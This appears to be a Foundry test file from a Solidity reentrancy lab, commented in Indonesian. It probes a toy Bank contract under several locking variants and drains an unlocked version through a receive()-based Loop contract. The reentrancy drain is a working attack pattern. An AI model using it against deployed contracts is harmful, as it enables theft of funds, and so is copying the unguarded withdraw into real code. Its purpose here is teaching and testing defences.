// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;
import {Test, console2} from "forge-std/Test.sol";
import "./CallStack.sol";
/// Mencatat keadaan bank tepat saat HYPE tiba, lalu sesudah tiap percobaan.
contract Prober {
    Bank bank; Club club; address partner; uint8 public tries;
    constructor(Bank b, Club c, address p) { bank = b; club = c; partner = p; }
    function start() external payable { bank.deposit{value: msg.value}(); see("sesudah setor"); bank.withdrawAll(); see("sesudah withdrawAll"); }
    function see(string memory s) internal view { console2.log(s); console2.log("   isi bank, kontrak Budi", address(bank).balance / 1e18, address(this).balance / 1e18); console2.log("   catatan Budi, partner, kunci", bank.balanceOf(address(this)) / 1e18, bank.balanceOf(partner) / 1e18, bank.locked()); }
    function why(bytes memory e) internal pure returns (string memory) { assembly { e := add(e, 4) } return abi.decode(e, (string)); }
    receive() external payable {
        see("  di dalam receive");
        try bank.withdrawAll() { console2.log("  withdrawAll ok"); } catch Error(string memory e) { console2.log("  withdrawAll gagal:", e); }
        try club.join() { console2.log("  join ok"); } catch Error(string memory e) { console2.log("  join gagal:", e); }
        try bank.transfer(partner, msg.value) { console2.log("  transfer ok"); } catch Error(string memory e) { console2.log("  transfer gagal:", e); } catch { console2.log("  transfer gagal: tanpa pesan"); }
        see("  sesudah tiga percobaan");
    }
}
contract BankNoLock is Bank {
    function withdrawAll() external override { _withdrawThenRecord(); }
    function transfer(address to, uint256 amount) external override { _transfer(to, amount); }
}
contract TraceTest is Test {
    receive() external payable {}
    function test_trace() public {
        address partner = makeAddr("partner"); address ani = makeAddr("ani");
        Bank[3] memory b = [Bank(new BankOneLock()), new BankTwoLocks(), new BankRecordFirst()];
        for (uint i; i < 3; i++) { console2.log("=== versi", i); Club c = new Club(b[i]); Prober x = new Prober(b[i], c, partner);
            vm.deal(ani, 4 ether); vm.prank(ani); b[i].deposit{value: 4 ether}(); vm.deal(address(this), 2 ether); x.start{value: 2 ether}(); }
    }
    // Bank tanpa kunci: versi lab 1, angka visual.
    function test_noLock() public {
        address ani = makeAddr("ani"); BankNoLock b = new BankNoLock(); vm.deal(ani, 4 ether); vm.prank(ani); b.deposit{value: 4 ether}();
        Loop l = new Loop(b); vm.deal(address(this), 2 ether); l.start{value: 2 ether}(); console2.log("tanpa kunci: bank, Budi, catatan Ani", address(b).balance / 1e18, address(l).balance / 1e18, b.balanceOf(ani) / 1e18);
    }
}
contract Loop { Bank b; uint256 public n; constructor(Bank b_) { b = b_; } function start() external payable { b.deposit{value: msg.value}(); b.withdrawAll(); }
    receive() external payable { n++; console2.log("tarikan, bank, Budi", n, address(b).balance / 1e18, address(this).balance / 1e18); if (address(b).balance >= msg.value) b.withdrawAll(); } }
